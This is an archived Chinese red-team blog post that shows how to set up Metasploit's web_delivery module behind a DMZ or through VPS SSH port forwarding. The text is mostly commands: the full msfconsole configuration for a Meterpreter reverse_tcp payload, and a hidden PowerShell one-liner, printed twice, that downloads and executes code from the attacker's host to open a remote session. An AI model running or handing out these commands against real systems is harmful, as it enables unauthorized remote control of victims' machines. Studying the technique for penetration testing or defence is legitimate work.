---
title: DMZ下使用web_delivery 介绍
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Use_Web_delivery_Under_DMZ.html
published_at: '2016-05-13'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- metasploit
summary: 之前碰到的问题，自己的主机做了DMZ，设置[b]web_delivery[/b]时，发现将lhost设置成外网ip，则脚本不能运行，如果设置成内网ip，则反弹payload反弹的地址为内网地址，即不可能获取到会话，查看详细配置信息，发现存在reverselistenerbindaddress
  设置选项，解决了此问题，当...
license: 版权归原作者所有
content_hash: sha256:6ae60b510b44e9802ae494e25e79525494ca3625bfb686c2c6955bd877e5407b
---

> **原文标题**：DMZ下使用web_delivery 介绍
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Use_Web_delivery_Under_DMZ.html>
> **发布日期**：2016-05-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

之前碰到的问题，自己的主机做了DMZ，设置[b]web_delivery[/b]时，发现将lhost设置成外网ip，则脚本不能运行，如果设置成内网ip，则反弹payload反弹的地址为内网地址，即不可能获取到会话，查看详细配置信息，发现存在reverselistenerbindaddress 设置选项，解决了此问题，当然，此参数也适用于用vps转发端口使用本地msf的情况。详细配置如下：

使用vps转发 8081 端口到本地8081端口 (web_delivery服务端口)

```css
ssh -N -R 8081:ip:8081 user@ip
```

使用vps转发 6666 端口到本地6666端口 （web_delivery payload 监听端口）

```css
ssh -N -R 6666:ip:6666 user@ip
```

msf开启并配置web_delivery

```gams
msf > use exploit/multi/script/web_delivery
msf exploit(web_delivery) > set target 2
target => 2
msf exploit(web_delivery) > set payload windows/meterpreter/reverse_tcp
payload => windows/meterpreter/reverse_tcp
msf exploit(web_delivery) > set SRVPORT 8081
SRVPORT => 8081
msf exploit(web_delivery) > set URIPATH /
URIPATH => /
msf exploit(web_delivery) > set lhost ip  #外网ip地址
lhost => ip
msf exploit(web_delivery) > set lport 6666
lport => 6666
msf exploit(web_delivery) > set reverselistenerbindaddress 192.168.2.100 #内网ip地址
reverselistenerbindaddress => 192.168.2.100
msf exploit(web_delivery) > exploit
[*] Exploit running as background job.

[*] Started reverse TCP handler on 192.168.2.100:6666
msf exploit(web_delivery) > [*] Using URL: http://0.0.0.0:8081/
[*] Local IP: http://192.168.2.100:8081/
[*] Server started.
[*] Run the following command on the target machine:
powershell.exe -nop -w hidden -c $k=new-object net.webclient;$k.proxy=[Net.WebRequest]::GetSystemWebProxy();$k.Proxy.Credentials=[Net.CredentialCache]::DefaultCredentials;IEX $k.downloadstring('http://外网ip:8081/');
```

客户端执行：
`powershell.exe -nop -w hidden -c $k=new-object net.webclient;$k.proxy=[Net.WebRequest]::GetSystemWebProxy();$k.Proxy.Credentials=[Net.CredentialCache]::DefaultCredentials;IEX $k.downloadstring('http://外网ip:8081/');`

内网msf获取meterpreter会话。

DMZ情形下，不需要做端口转发，只需要把lhost设置为外网ip地址，reverselistenerbindaddress 设置为内网ip地址即可。
